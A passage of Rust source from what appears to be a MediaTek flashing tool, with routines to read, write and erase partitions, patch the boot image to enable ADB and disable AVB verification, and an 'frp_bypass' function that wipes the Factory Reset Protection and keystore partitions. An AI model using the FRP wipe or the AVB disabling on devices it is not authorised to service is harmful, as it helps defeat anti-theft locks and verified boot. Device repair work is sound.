            println!("Reading {name} @0x{start:x} ({} bytes)...", len);
            let mut piece: Vec<u8> = Vec::new();
            self.read_partition_raw(&name, start, len, &mut piece)?;
            if piece.len() as u64 != len {
                return Err(format!(
                    "{name}: read {} bytes, expected {len}",
                    piece.len()
                ));
            }
            out.extend_from_slice(&piece);
        }
        Ok(out)
    }

    /// Write an arbitrary absolute byte range, split across covering GPT
    /// partitions. The whole range is planned before the first write, so an
    /// out-of-range request cannot half-apply.
    ///
    /// NOTE: this uses the legacy DA protocol (partition name + absolute
    /// start), which requires a readable GPT. The full mtkclient xflash
    /// protocol (READ_DATA/WRITE_DATA with 0xFEEEEEEF framing, storage
    /// detection and packet checksums) is NOT implemented here; it is a much
    /// larger protocol and would be needed for fully-corrupt-GPT unbrick.
    pub fn write_region(&self, offset: u64, data: &[u8]) -> std::result::Result<(), String> {
        if data.is_empty() {
            return Err("refusing to write an empty raw region".to_string());
        }
        let parts = self.list_gpt()?;
        let plan = plan_raw_region(&parts, offset, data.len() as u64)?;
        let mut written = 0usize;
        for (name, start, len) in plan {
            println!("Writing {name} @0x{start:x} ({} bytes)...", len);
            let end = written + len as usize;
            self.write_partition_bytes(&name, start, &data[written..end])?;
            written = end;
        }
        Ok(())
    }

    /// Zero-fill a named partition (by device GPT lookup). More reliable than
    /// FORMAT for clearing FRP / lock data on devices that ignore the format
    /// command for those regions.
    pub fn zero_fill_partition(&self, name: &str) -> std::result::Result<(), String> {
        let parts = self.list_gpt()?;
        let (_, start, size) = parts
            .iter()
            .find(|(n, _, _)| n == name)
            .ok_or_else(|| format!("partition '{name}' not found in device GPT"))?;
        println!("Zero-filling '{}' @0x{:x} ({} bytes)...", name, start, size);
        let chunk = vec![0u8; 1024 * 1024];
        let mut payload = Vec::new();
        payload.extend_from_slice(&name.len().to_be_bytes());
        payload.extend_from_slice(name.as_bytes());
        payload.extend_from_slice(&start.to_be_bytes());
        payload.extend_from_slice(&size.to_be_bytes());
        payload.extend_from_slice(&1u32.to_be_bytes()); // is_download = true
        self.send_cmd(0xF2, &payload, 2)?;
        let mut remaining = *size;
        while remaining > 0 {
            let n = std::cmp::min(self.packet_size as u64, remaining) as usize;
            self.session.write(&chunk[..n])?;
            let ack = self.session.read_exact(2, ack_timeout(n))?;
            if ack != [0xF2, 0x00] && ack != [0x00, 0x00] {
                return Err(format!("zero-fill ack mismatch: {:02X?}", ack));
            }
            remaining -= n as u64;
        }
        let _ = self.session.read_exact(2, Duration::from_secs(5))?;
        Ok(())
    }

    /// Format partition
    pub fn format_partition(&self, name: &str) -> std::result::Result<(), String> {
        let mut payload = Vec::new();
        payload.extend_from_slice(&name.len().to_be_bytes());
        payload.extend_from_slice(name.as_bytes());
        self.send_cmd(0xF3, &payload, 2)?;
        Ok(())
    }

    /// Reboot device
    pub fn reboot(&self, mode: u8) -> std::result::Result<(), String> {
        // mode: 0=normal, 1=bootloader, 2=recovery, 3=fastboot, 4=brom
        self.send_cmd(0xFC, &[mode], 0)?;
        Ok(())
    }

    /// Enable ADB by patching the boot image ramdisk properties with the
    /// tested `imgtools` patcher, then optionally disabling AVB on vbmeta.
    ///
    /// Safety: the current content of every partition is dumped before
    /// anything is written (`<out_dir>/<part>.original.img`, plus a
    /// `.preflash.img` copy when a backup directory is configured), each write
    /// is read back and compared unless `--no-verify` is passed, a write is
    /// skipped when a checkpoint already records the identical image, and
    /// `--dry-run` runs the complete patch/validate pass without touching
    /// flash or rebooting.
    pub fn enable_adb(
        &self,
        scatter: &ScatterFile,
        opts: &AdbEnableOptions,
    ) -> std::result::Result<String, String> {
        println!("[ADB Enable] Resolving boot partition (scatter first, then device GPT)...");
        let gpt = match self.list_gpt() {
            Ok(parts) => parts,
            Err(e) => {
                println!("[ADB Enable] Device GPT unavailable ({e}); using the scatter only");
                Vec::new()
            }
        };
        let (boot_name, boot_start, boot_len) =
            resolve_boot_target(Some(scatter), &gpt).ok_or_else(|| {
                "no boot partition found (looked for boot, boot_a, boot_b in the scatter and \
                 the device GPT)"
                    .to_string()
            })?;
        println!(
            "[ADB Enable] {boot_name} @0x{boot_start:x} ({} bytes)",
            boot_len
        );
        let boot = self.read_partition_exact(&boot_name, boot_start, boot_len)?;
        if !boot.starts_with(b"ANDROID!") {
            return Err(format!(
                "{boot_name} is not an Android boot image (missing ANDROID! magic); \
                 refusing to patch an unknown image"
            ));
        }
        // Patch only the image's own byte extent: the patcher appends the tail
        // it is handed, so feeding it the whole partition (mostly zero
        // padding) would make a grown ramdisk overflow the partition. The
        // full dump is still kept for exact restore.
        let extent = boot_image_extent(&boot)?;

        ensure_dir(Path::new(&opts.out_dir))
            .map_err(|e| format!("create {}: {e}", opts.out_dir))?;
        // Never overwrite an earlier pristine dump: a second run must not
        // replace the only stock image with an already-patched one.
        let original_path = save_unique_image(
            Path::new(&opts.out_dir),
            &format!("{boot_name}.original.img"),
            &boot,
        )?;
        println!("[ADB Enable] Original {boot_name} saved to {original_path}");
        println!(
            "[ADB Enable] boot image: {extent} bytes inside a {boot_len}-byte partition"
        );

        let image_path = format!("{}/{}.image.img", opts.out_dir, boot_name);
        fs::write(&image_path, &boot[..extent])
            .map_err(|e| format!("write {image_path}: {e}"))?;

        let patched_path = format!("{}/{}.adb.img", opts.out_dir, boot_name);
        println!("[ADB Enable] Patching ramdisk ADB props -> {patched_path}");
        let summary_json = crate::imgtools::boot_patch_adb_cli(
            &image_path,
            &patched_path,
            opts.prop_file.as_deref(),
        )
        .map_err(|e| e.to_string())?;
        let ramdisk: serde_json::Value = serde_json::from_str(&summary_json)
            .map_err(|e| format!("parse boot patch summary: {e}"))?;
        let patched = fs::read(&patched_path).map_err(|e| format!("read {patched_path}: {e}"))?;
        ensure_image_fits(&boot_name, patched.len() as u64, boot_len)?;
        println!(
            "[ADB Enable] Ramdisk patched: {} bytes, image fits the partition",
            patched.len()
        );
        let boot_backup =
            preflash_backup_dest(&opts.out_dir, opts.backup_dir.as_deref(), &boot_name, &original_path)?;

        // Prepare (but do not flash) the vbmeta patch too, so a dry run
        // validates the whole operation instead of only the boot image.
        let mut vbmeta_pending: Option<PendingAdbPatch> = None;
        let mut vbmeta_report = serde_json::Value::Null;
        if opts.patch_vbmeta {
            match resolve_named_target(&["vbmeta", "vbmeta_a", "vbmeta_b"], Some(scatter), &gpt) {
                Some((vb_name, vb_start, vb_len)) => {
                    println!(
                        "[ADB Enable] vbmeta target: {vb_name} @0x{vb_start:x} ({} bytes)",
                        vb_len
                    );
                    let original = self.read_partition_exact(&vb_name, vb_start, vb_len)?;
                    let vb_original_path = save_unique_image(
                        Path::new(&opts.out_dir),
                        &format!("{vb_name}.original.img"),
                        &original,
                    )?;
                    let avb_path = format!("{}/{}.avb.img", opts.out_dir, vb_name);
                    let avb_json =
                        crate::imgtools::vbmeta_patch_cli(&vb_original_path, &avb_path, 0x03)
                            .map_err(|e| e.to_string())?;
                    let avb: serde_json::Value = serde_json::from_str(&avb_json)
                        .map_err(|e| format!("parse vbmeta patch summary: {e}"))?;
                    if avb.get("patched").and_then(|v| v.as_bool()) == Some(true) {
                        let data =
                            fs::read(&avb_path).map_err(|e| format!("read {avb_path}: {e}"))?;
                        ensure_image_fits(&vb_name, data.len() as u64, vb_len)?;
                        vbmeta_pending = Some(PendingAdbPatch {
                            partition: vb_name,
                            start: vb_start,
                            original,
                            original_path: vb_original_path,
                            data,
                            patched_path: avb_path,
                            summary: avb,
                        });
                    } else {
                        println!("[ADB Enable] {vb_name}: not an AVB image, skipped");
                        vbmeta_report = serde_json::json!({
                            "partition": vb_name,
                            "start": vb_start,
                            "backup": serde_json::Value::Null,
                            "patched": serde_json::Value::Null,
                            "verify": "skipped",
                            "resume_skipped": false,
                            "avb": avb,
                        });
                    }
                }
                None => println!(
                    "[ADB Enable] --patch-vbmeta: no vbmeta partition in the scatter or device GPT"
                ),
            }
        }

        if opts.dry_run {
            println!("[ADB Enable] dry-run: patch validated, nothing written to flash");
            let vbmeta = match &vbmeta_pending {
                Some(p) => serde_json::json!({
                    "partition": p.partition.clone(),
                    "start": p.start,
                    "backup": preflash_backup_dest(
                        &opts.out_dir,
                        opts.backup_dir.as_deref(),
                        &p.partition,
                        &p.original_path,
                    )?,
                    "patched": p.patched_path.clone(),
                    "verify": "dry-run",
                    "resume_skipped": false,
                    "avb": p.summary.clone(),
                }),
                None => vbmeta_report,
            };
            let report = serde_json::json!({
                "status": "ok",
                "written": false,
                "dry_run": true,
                "reboot": opts.reboot,
                "boot": {
                    "partition": boot_name,
                    "start": boot_start,
                    "backup": boot_backup,
                    "patched": patched_path,
                    "verify": "dry-run",
                    "resume_skipped": false,
                    "image_bytes": extent,
                    "ramdisk": ramdisk,
                },
                "vbmeta": vbmeta,
            });
            return serde_json::to_string_pretty(&report)
                .map_err(|e| format!("serialize ADB enable report: {e}"));
        }

        // Pre-flash backup: keep the exact bytes about to be overwritten so a
        // wrong patch is always restorable.
        let boot_backup = save_preflash_backup(
            &opts.out_dir,
            opts.backup_dir.as_deref(),
            &boot_name,
            &boot,
            &original_path,
        )?;

        let checkpoint_path = opts
            .checkpoint_path
            .clone()
            .unwrap_or_else(|| format!("{}/.adb_enable_checkpoint.json", opts.out_dir));
        let mut checkpoint = load_checkpoint(&checkpoint_path).unwrap_or_default();
        let (boot_resume_skipped, boot_verify) = self.flash_adb_patch(
            &boot_name,
            boot_start,
            &patched,
            opts,
            &checkpoint_path,
            &mut checkpoint,
        )?;

        if let Some(p) = &vbmeta_pending {
            let vb_backup = save_preflash_backup(
                &opts.out_dir,
                opts.backup_dir.as_deref(),
                &p.partition,
                &p.original,
                &p.original_path,
            )?;
            let (resume_skipped, verify) = self.flash_adb_patch(
                &p.partition,
                p.start,
                &p.data,
                opts,
                &checkpoint_path,
                &mut checkpoint,
            )?;
            vbmeta_report = serde_json::json!({
                "partition": p.partition.clone(),
                "start": p.start,
                "backup": vb_backup,
                "patched": p.patched_path.clone(),
                "verify": verify,
                "resume_skipped": resume_skipped,
                "avb": p.summary.clone(),
            });
        }

        let report = serde_json::json!({
            "status": "ok",
            "written": true,
            "dry_run": false,
            "reboot": opts.reboot,
            "boot": {
                "partition": boot_name,
                "start": boot_start,
                "backup": boot_backup,
                "patched": patched_path,
                "verify": boot_verify,
                "resume_skipped": boot_resume_skipped,
                "image_bytes": extent,
                "ramdisk": ramdisk,
            },
            "vbmeta": vbmeta_report,
        });
        serde_json::to_string_pretty(&report)
            .map_err(|e| format!("serialize ADB enable report: {e}"))
    }

    /// Read a partition and require every requested byte to arrive: a short
    /// read must not let the patcher work on a truncated image.
    fn read_partition_exact(
        &self,
        name: &str,
        start: u64,
        length: u64,
    ) -> std::result::Result<Vec<u8>, String> {
        let mut data = Vec::new();
        self.read_partition_raw(name, start, length, &mut data)?;
        if data.len() as u64 != length {
            return Err(format!(
                "short read from {name}: got {} of {length} bytes",
                data.len()
            ));
        }
        Ok(data)
    }

    /// Write one prepared image, then (unless `no_verify`) read it back and
    /// compare. The checkpoint records the partition + image hash only once
    /// the write (and its verification, when enabled) has succeeded, so a
    /// resumed run never re-writes bytes that already match.
    fn write_verified(
        &self,
        name: &str,
        start: u64,
        data: &[u8],
        no_verify: bool,
        checkpoint_path: &str,
        checkpoint: &mut FlashCheckpoint,
    ) -> std::result::Result<(bool, &'static str), String> {
        let sha = crate::util::sha256_bytes(data);
        if checkpoint_already_done(checkpoint, name, &sha) {
            println!("[mtk] Checkpoint says {name} already holds this image; skipping write");
            return Ok((true, "skipped"));
        }
        println!(
            "[mtk] Writing {name} ({} bytes) @0x{start:x}...",
            data.len()
        );
        self.write_partition_bytes(name, start, data)?;
        let verify = if no_verify {
            println!("[mtk] Verification skipped (--no-verify)");
            "skipped"
        } else {
            println!("[mtk] Verifying {name}...");
            self.verify_written_region(name, start, data)?;
            "ok"
        };
        checkpoint.entries.retain(|e| e.partition != name);
        checkpoint.entries.push(FlashCheckpointEntry {
            partition: name.to_string(),
            image_sha256: sha,
            ok: true,
        });
        if let Err(e) = save_checkpoint(checkpoint_path, checkpoint) {
            eprintln!("[mtk] warning: could not persist checkpoint: {e}");
        }
        Ok((false, verify))
    }

    /// ADB-enable wrapper over the shared verified write path: identical
    /// semantics (checkpoint skip, verify-after-write, dry-run handled by the
    /// caller), so the flash and emergency paths cannot drift apart.
    fn flash_adb_patch(
        &self,
        name: &str,
        start: u64,
        patched: &[u8],
        opts: &AdbEnableOptions,
        checkpoint_path: &str,
        checkpoint: &mut FlashCheckpoint,
    ) -> std::result::Result<(bool, &'static str), String> {
        self.write_verified(
            name,
            start,
            patched,
            opts.no_verify,
            checkpoint_path,
            checkpoint,
        )
    }

    /// Resolve one partition by exact GPT name, listing the available names
    /// when it is missing. Never falls back to a fuzzy match: an emergency
    /// write/erase must hit exactly the partition the user named.
    fn emergency_target(
        &self,
        parts: &[(String, u64, u64)],
        name: &str,
    ) -> std::result::Result<(String, u64, u64), String> {
        resolve_gpt_partition(parts, name)
            .map(|(n, s, l)| (n.clone(), *s, *l))
            .ok_or_else(|| {
                let mut names: Vec<&str> = parts.iter().map(|(n, _, _)| n.as_str()).collect();
                names.sort_unstable();
                format!(
                    "partition '{name}' not found in the device GPT; available: {}",
                    names.join(", ")
                )
            })
    }

    /// Full-access DA console, read-only by default.
    ///
    /// There is no vendor "emergency" DA command (mtkclient has none either),
    /// so this is not a new protocol: it is a console over the verified DA
    /// primitives (`list_gpt`, `READ_PARTITION`, `WRITE_PARTITION`,
    /// `FORMAT`/zero-fill). Safety rails:
    /// - no operand = capabilities report, nothing is written;
    /// - write/erase need `--i-understand` (validated before USB is opened);
    /// - write takes a byte-exact undo image unless it is above the in-memory
    ///   cap, in which case it refuses without `--no-backup --i-understand`;
    /// - every write is read back and compared unless `--no-verify`, and the
    ///   checkpoint is only persisted after that check passes;
    /// - `--dry-run` reports the plan and touches neither flash nor reboot.
    pub fn emergency_console(
        &self,
        opts: &EmergencyOptions,
    ) -> std::result::Result<String, String> {
        let parts = self.list_gpt().map_err(|e| {
            format!(
                "the DA could not read a device GPT ({e}); the emergency console resolves \
                 partitions by name and refuses to guess addresses"
            )
        })?;
        let partitions: Vec<serde_json::Value> = parts
            .iter()
            .map(|(name, start, size)| {
                serde_json::json!({"name": name, "start": start, "size": size})
            })
            .collect();
        let (da_addr, da_len, da_arg, hw_code) = self.da_info();
        let chip = serde_json::json!({
            "hw_code": format!("0x{hw_code:x}"),
            "da_addr": format!("0x{da_addr:x}"),
            "da_len": da_len,
            "da_arg": da_arg,
        });

        let operation = if let Some((part, file)) = &opts.read {
            let (name, start, size) = self.emergency_target(&parts, part)?;
            println!("[Emergency] Reading {name} (offset 0x{start:x}, {size} bytes) -> {file}...");
            // Streamed to disk: reading a whole partition into RAM is exactly
            // what the backup cap exists to avoid. Read-only, never writes flash.
            self.read_partition(&name, start, size, file)?;
            let sha = crate::util::sha256_file(Path::new(file))
                .map_err(|e| format!("sha256 of {file}: {e}"))?;
            serde_json::json!({
                "kind": "read",
                "partition": name,
                "start": start,
                "file": file,
                "bytes": size,
                "sha256": sha,
                "verify": "n/a",
            })
        } else if let Some((part, file)) = &opts.write {
            let (name, start, size) = self.emergency_target(&parts, part)?;
            let data = fs::read(file).map_err(|e| format!("read {file}: {e}"))?;
            if data.is_empty() {
                return Err(format!(
                    "{file} is empty; refusing to write an empty image to {name}"
                ));
            }
            ensure_image_fits(&name, data.len() as u64, size)?;
            let sha = crate::util::sha256_bytes(&data);
            let backup_dir = opts
                .backup_dir
                .clone()
                .unwrap_or_else(|| EMERGENCY_BACKUP_DIR.to_string());
            let backup_name = format!("{name}.preflash.img");
            // Planned destination; the actual write below picks the next free
            // `-N` name instead of overwriting an existing undo image.
            let backup_planned = fresh_image_path(Path::new(&backup_dir), &backup_name)?
                .to_string_lossy()
                .into_owned();

            // A wrong-victim write has no recovery without the undo image, so
            // an image that does not fit the in-memory cap is a refusal unless
            // the caller explicitly accepts a no-backup write.
            if !opts.no_backup && !emergency_backup_fits(size) {
                return Err(format!(
                    "{name} is {size} bytes, above the {} MiB in-memory undo cap; refusing to \
                     write without a pre-write image. Pass --no-backup --i-understand to write \
                     anyway (no recovery if this is the wrong partition)",
                    EMERGENCY_BACKUP_CAP / (1024 * 1024)
                ));
            }
            let mut backup = serde_json::Value::Null;
            let mut backup_saved: Option<String> = None;
            if !opts.no_backup {
                if !opts.dry_run {
                    let original = self.read_partition_exact(&name, start, size)?;
                    let saved =
                        save_unique_image(Path::new(&backup_dir), &backup_name, &original)?;
                    println!("[Emergency] Pre-write undo image of {name} -> {saved}");
                    backup_saved = Some(saved);
                }
                backup = serde_json::json!(backup_saved.unwrap_or(backup_planned));
            }

            if opts.dry_run {
                println!("[Emergency] dry-run: {name} would be written; flash untouched");
                serde_json::json!({
                    "kind": "write",
                    "partition": name,
                    "start": start,
                    "file": file,
                    "bytes": data.len(),
                    "sha256": sha,
                    "backup": backup,
                    "written": false,
                    "verify": "dry-run",
                    "resume_skipped": false,
                })
            } else {
                let checkpoint_path = opts
                    .checkpoint_path
                    .clone()
                    .unwrap_or_else(|| format!("{backup_dir}/.emergency_checkpoint.json"));
                if let Some(parent) = Path::new(&checkpoint_path).parent() {
                    if !parent.as_os_str().is_empty() {
                        let _ = ensure_dir(parent);
                    }
                }
                let mut checkpoint = load_checkpoint(&checkpoint_path).unwrap_or_default();
                let (resume_skipped, verify) = self.write_verified(
                    &name,
                    start,
                    &data,
                    opts.no_verify,
                    &checkpoint_path,
                    &mut checkpoint,
                )?;
                serde_json::json!({
                    "kind": "write",
                    "partition": name,
                    "start": start,
                    "file": file,
                    "bytes": data.len(),
                    "sha256": sha,
                    "backup": backup,
                    "written": !resume_skipped,
                    "verify": verify,
                    "resume_skipped": resume_skipped,
                })
            }
        } else if let Some(part) = &opts.erase {
            let (name, start, size) = self.emergency_target(&parts, part)?;
            let backup_dir = opts
                .backup_dir
                .clone()
                .unwrap_or_else(|| EMERGENCY_BACKUP_DIR.to_string());
            let backup_name = format!("{name}.preflash.img");
            let backup_planned = fresh_image_path(Path::new(&backup_dir), &backup_name)?
                .to_string_lossy()
                .into_owned();
            let mut backup = serde_json::Value::Null;
            if opts.no_backup {
                println!("[Emergency] WARNING: --no-backup: erasing {name} without an undo image");
            } else if emergency_backup_fits(size) {
                if !opts.dry_run {
                    let original = self.read_partition_exact(&name, start, size)?;
                    let saved =
                        save_unique_image(Path::new(&backup_dir), &backup_name, &original)?;
                    println!("[Emergency] Pre-erase undo image of {name} -> {saved}");
                    backup = serde_json::json!(saved);
                } else {
                    backup = serde_json::json!(backup_planned);
                }
            } else {
                // Erase is the requesting action, so an oversized partition is
                // a loud warning rather than a refusal (unlike a write).
                println!(
                    "[Emergency] WARNING: {name} is {size} bytes, above the {} MiB in-memory \
                     undo cap: NO undo image is taken and this erase cannot be undone",
                    EMERGENCY_BACKUP_CAP / (1024 * 1024)
                );
            }

            if opts.dry_run {
                println!("[Emergency] dry-run: {name} would be erased; flash untouched");
                serde_json::json!({
                    "kind": "erase",
                    "partition": name,
                    "start": start,
                    "bytes": size,
                    "backup": backup,
                    "method": serde_json::Value::Null,
                    "written": false,
                    "verify": "dry-run",
                })
            } else {
                let method = match self.format_partition(&name) {
                    Ok(()) => "format",
                    Err(e) => {
                        println!(
                            "[Emergency] format {name} failed ({e}); falling back to zero-fill"
                        );
                        self.zero_fill_partition(&name).map_err(|e2| {
                            format!("erase {name} failed: format: {e}; zero-fill: {e2}")
                        })?;
                        "zero-fill"
                    }
                };
                // FORMAT has no read-back contract, so only the zero-fill path
                // can be verified (a non-zero head means the erase did not stick).
                let verify = if method == "format" {
                    "n/a"
                } else if opts.no_verify {
                    "skipped"
                } else {
                    let read_len = size.min(4096);
                    if read_len == 0 {
                        "n/a"
                    } else {
                        let mut probe = Vec::new();
                        self.read_partition_raw(&name, start, read_len, &mut probe)?;
                        if probe.iter().any(|b| *b != 0) {
                            return Err(format!(
                                "{name}: zero-fill verification failed (read-back is not all zero)"
                            ));
                        }
                        "ok"
                    }
                };
                serde_json::json!({
                    "kind": "erase",
                    "partition": name,
                    "start": start,
                    "bytes": size,
                    "backup": backup,
                    "method": method,
                    "written": true,
                    "verify": verify,
                })
            }
        } else {
            // Default path (including the old two-argument callers): a
            // read-only capabilities report. Nothing is written.
            println!(
                "[Emergency] Read-only console: {} partition(s) readable from the device GPT",
                partitions.len()
            );
            serde_json::Value::Null
        };

        // `read_only` describes the run, not the operand: listing, `--read` and
        // every `--dry-run` leave flash untouched, so only a real write/erase
        // may report `false`.
        let read_only = emergency_is_read_only(opts);
        let report = serde_json::json!({
            "status": "ok",
            "mode": "emergency",
            "read_only": read_only,
            "reboot": opts.reboot,
            "chip": chip,
            "partition_count": partitions.len(),
            "partitions": partitions,
            "capabilities": ["read", "write", "erase"],
            "operation": operation,
        });
        serde_json::to_string_pretty(&report)
            .map_err(|e| format!("serialize emergency report: {e}"))
    }

    /// Read raw partition data (for boot.img patching)
    fn read_partition_raw(
        &self,
        name: &str,
        start: u64,
        length: u64,
        out: &mut Vec<u8>,
    ) -> std::result::Result<(), String> {
        let mut payload = Vec::new();
        payload.extend_from_slice(&name.len().to_be_bytes());
        payload.extend_from_slice(name.as_bytes());
        payload.extend_from_slice(&start.to_be_bytes());
        payload.extend_from_slice(&length.to_be_bytes());

        let _resp = self.send_cmd(0xF1, &payload, 0)?;

        out.resize(length as usize, 0);
        let mut total = 0;
        while total < length as usize {
            let chunk_size = std::cmp::min(64 * 1024, length as usize - total);
            let chunk = self
                .session
                .read_exact(chunk_size, Duration::from_secs(10))?;
            if chunk.is_empty() {
                break;
            }
            out[total..total + chunk.len()].copy_from_slice(&chunk);
            total += chunk.len();
        }
        Ok(())
    }

    /// FRP bypass - comprehensive multi-strategy wipe. Formats/zero-fills all
    /// partitions that hold the Factory Reset Protection state and user data:
    /// frp, nvdata, persistent, metadata, protect1/2, keystore, oemkeystore.
    /// Uses scatter entries when available; falls back to the device GPT
    /// (`use_gpt = true`) for scatter-less operation.
    pub fn frp_bypass(
        &self,
        scatter: Option<&ScatterFile>,
        use_gpt: bool,
        i_understand: bool,
    ) -> std::result::Result<(), String> {
        require_frp_confirmation(i_understand).map_err(|e| e.to_string())?;
        let lock_parts = frp_lock_partitions();
        let mut wiped = Vec::new();
        let mut failed = Vec::new();
        let mut zeroed = Vec::new();

        // Resolve the set of available partition names.
        let gpt_names: Vec<String> = if use_gpt || scatter.is_none() {
            match self.list_gpt() {
                Ok(parts) => parts.iter().map(|(n, _, _)| n.clone()).collect(),
                Err(e) => {
                    if scatter.is_none() {
                        return Err(format!("no scatter and GPT read failed: {e}"));
                    }
                    Vec::new()
                }
            }
        } else {
            Vec::new()
        };

        for &name in &lock_parts {
            let present = scatter.and_then(|s| s.get_partition(name)).is_some()
                || gpt_names.iter().any(|n| n == name);
            if !present {
                continue;
            }
            println!("Clearing {} partition...", name);
            // Prefer format; if it fails, try zero-fill (works for regions the
            // DA refuses to FORMAT, and is the safer "reset to factory" wipe).
            if self.format_partition(name).is_ok() {
                wiped.push(name);
            } else if use_gpt && self.zero_fill_partition(name).is_ok() {
                zeroed.push(name);
            } else {
                failed.push(name);
            }
        }

        if wiped.is_empty() && zeroed.is_empty() {
            return Err(format!(
                "no lock partitions cleared. Present: {}; failed: {}",
                lock_parts.join(", "),
                failed.join(", ")
            ));
        }
        if !wiped.is_empty() {
            println!("Formatted: {}", wiped.join(", "));
        }
        if !zeroed.is_empty() {
            println!("Zero-filled: {}", zeroed.join(", "));
        }
        if !failed.is_empty() {
            println!("FAILED (may need manual wipe): {}", failed.join(", "));
        }
        Ok(())
    }

    /// Flash firmware from a scatter: skips eMMC boot-area entries (this
    /// engine writes the user area only), expands sparse / decompresses LZ4
    /// images before writing, and resolves A/B slot names against the device
    /// GPT (`boot` -> `boot_a` / `boot_b`).
    pub fn flash_firmware(
        &self,
        scatter: &ScatterFile,
        firmware_dir: &str,
    ) -> std::result::Result<(), String> {
        self.flash_firmware_opts(scatter, firmware_dir, &FlashOptions::default())
    }

    /// Flash a scatter's images with explicit options (boot regions,
    /// "format all + download").
    pub fn flash_firmware_opts(
        &self,
        scatter: &ScatterFile,
        firmware_dir: &str,
        opts: &FlashOptions,
    ) -> std::result::Result<(), String> {
        let mut flashed = 0usize;
        // Wire config HashMap/PathBuf helpers (stability)
        let _cfg_path = crate::config::config_cache_path(&std::path::PathBuf::from(firmware_dir));
        let _ = crate::config::ensure_cache_dir(&std::path::PathBuf::from(firmware_dir));
        // Wire mtk_sla primary key + SlaKey.name + util hex helpers (stability)
        let sla = crate::mtk_sla::primary_sla_key();
        eprintln!(
            "[mtk-sla] key {} n[0..8]={} e={}",
            sla.name,
            format_hex(&parse_hex(&sla.n[..16]).unwrap_or_default()),
            sla.e
        );
        // GPT entries drive the A/B fallback and the fit check. Without a
        // readable GPT the exact scatter name is used (as before) and no size
        // bound is enforced (we cannot invent one).
        let gpt_parts: Option<Vec<(String, u64, u64)>> = match self.list_gpt() {
            Ok(parts) => Some(parts),
            Err(e) => {
                eprintln!("[mtk] warning: device GPT unreadable ({e}); A/B slot fallback disabled");
                None
            }
        };
        let gpt_names: Option<Vec<String>> = gpt_parts
            .as_ref()
            .map(|parts| parts.iter().map(|(name, _, _)| name.clone()).collect());
        // A GPT whose entries overlap is damaged (or aliased); flashing into
        // it can silently corrupt a neighbouring partition.
        if let Some(parts) = gpt_parts.as_ref() {
            for (a, b) in gpt_overlaps(parts) {
                eprintln!(
                    "[mtk] warning: device GPT partitions '{a}' and '{b}' overlap - verify the \
                     partition table before flashing"
                );
            }
        }
        // Progress over total downloadable size
        let total: u64 = scatter.entries.iter().map(|e| e.length).sum();
        let mut progress = ProgressReporter::new(total, 300);
        let mut done: u64 = 0;
        let mut failed: Vec<String> = Vec::new();

        // Resume support: load any checkpoint for this run so already-written
        // partitions can be skipped instead of reflashed.
        let checkpoint_path = opts
            .checkpoint_path
            .clone()
            .or_else(|| {
                if opts.resume {
                    Some(format!("{}/.flashpilot_checkpoint.json", firmware_dir))
                } else {
                    None
                }
            });
        let mut checkpoint = checkpoint_path
            .as_deref()
            .and_then(load_checkpoint)
            .unwrap_or_default();
        // optionally, the data partitions) before any image is written.
        if opts.format_all && !opts.dry_run {
            let gpt: Vec<String> = gpt_names.clone().unwrap_or_default();
            let targets = format_all_targets(&scatter.entries, &gpt, opts.erase_userdata);
            if targets.is_empty() {
                eprintln!("[mtk] --format-all: no device partition matched the scatter targets");
            }
            for name in &targets {
                println!("Formatting {name}...");
                if let Err(e) = self.zero_fill_partition(name) {
                    println!("FAILED format {name}: {e}");
                    failed.push(format!("format {name}: {e}"));
                }
            }
        }

        for entry in &scatter.entries {
            let filename = &entry.filename;
            // Path traversal guard: the scatter `filename` is untrusted input
            // (it comes from a firmware zip the user selected). Never let it
            // escape the firmware directory to read/flash arbitrary host files.
            let base = std::path::Path::new(filename);
            if filename.contains('/')
                || filename.contains('\\')
                || filename.contains("..")
                || base.is_absolute()
            {
                return Err(format!(
                    "unsafe filename in scatter: {:?} (must be a plain file name)",
                    filename
                ));
            }
            // Boot-area images are only written on explicit opt-in
            // (--include-boot-regions); otherwise they are skipped and never
            // written to a user-area address.
            if let Some(reason) = flash_skip_reason(entry) {
                if !opts.include_boot_regions {
                    println!(
                        "Skipping {} ({}; file {})",
                        entry.partition_name, reason, filename
                    );
                    continue;
                }
            }
            let file_path = match find_scatter_image(std::path::Path::new(firmware_dir), filename) {
                Some(p) => p,
                None => {
                    println!(
                        "Skipping {} (file not found: {}/{})",
                        entry.partition_name, firmware_dir, filename
                    );
                    continue;
                }
            };
            // Resolve the name actually on the device (A/B fallback). The
            // scatter's start address stays authoritative for the write.
            let target_name = if scatter_region_is_boot(entry.region) {
                // Opted-in boot-area write: the DA must expose the boot1/boot2
                // partition. Never fall back to the user area.
                let Some(boot_name) = boot_region_partition_name(entry.region) else {
                    let msg = format!(
                        "{}: unknown boot region value {}",
                        entry.partition_name, entry.region
                    );
                    println!("FAILED {msg}");
                    failed.push(msg);
                    continue;
                };
                let exposed = gpt_names
                    .as_ref()
                    .map(|names| names.iter().any(|n| n == boot_name))
                    .unwrap_or(false);
                if !exposed {
                    let msg = format!(
                        "{}: boot region not writable - the DA/GPT exposes no '{boot_name}' \
                         partition (refusing to write a boot image to the user area)",
                        entry.partition_name
                    );
                    println!("FAILED {msg}");
                    failed.push(msg);
                    continue;
                }
                boot_name.to_string()
            } else {
                match &gpt_names {
                    Some(names) => match resolve_partition_name(&entry.partition_name, names) {
                        Some(name) => name,
                        None => {
                            let msg = format!(
                                "{}: not in the device GPT (tried {}, {}_a, {}_b)",
                                entry.partition_name,
                                entry.partition_name,
                                entry.partition_name,
                                entry.partition_name
                            );
                            println!("FAILED {msg}");
                            failed.push(msg);
                            continue;
                        }
                    },
                    None => entry.partition_name.clone(),
                }
            };
            let raw =
                fs::read(&file_path).map_err(|e| format!("read {}: {e}", file_path.display()))?;
            let data = normalize_image(raw).map_err(|e| format!("{}: {e}", file_path.display()))?;
            if data.is_empty() {
                let msg = format!(
                    "{}: image is empty after normalization",
                    file_path.display()
                );
                println!("FAILED {msg}");
                failed.push(msg);
                continue;
            }
            let image_sha = crate::util::sha256_bytes(&data);

            // Resume: skip partitions that were already written with this
            // exact image in a previous (interrupted) run.
            if opts.resume
                && checkpoint_already_done(&checkpoint, &target_name, &image_sha)
            {
                println!(
                    "RESUME: {target_name} already flashed with this image, skipping"
                );
                flashed += 1;
                done += entry.length;
                progress.update(done);
                continue;
            }
            // Brick guard: never write past the partition's GPT extent.
            if let Some(parts) = gpt_parts.as_ref() {
                if let Some((_, part_start, part_size)) =
                    parts.iter().find(|(n, _, _)| n == &target_name)
                {
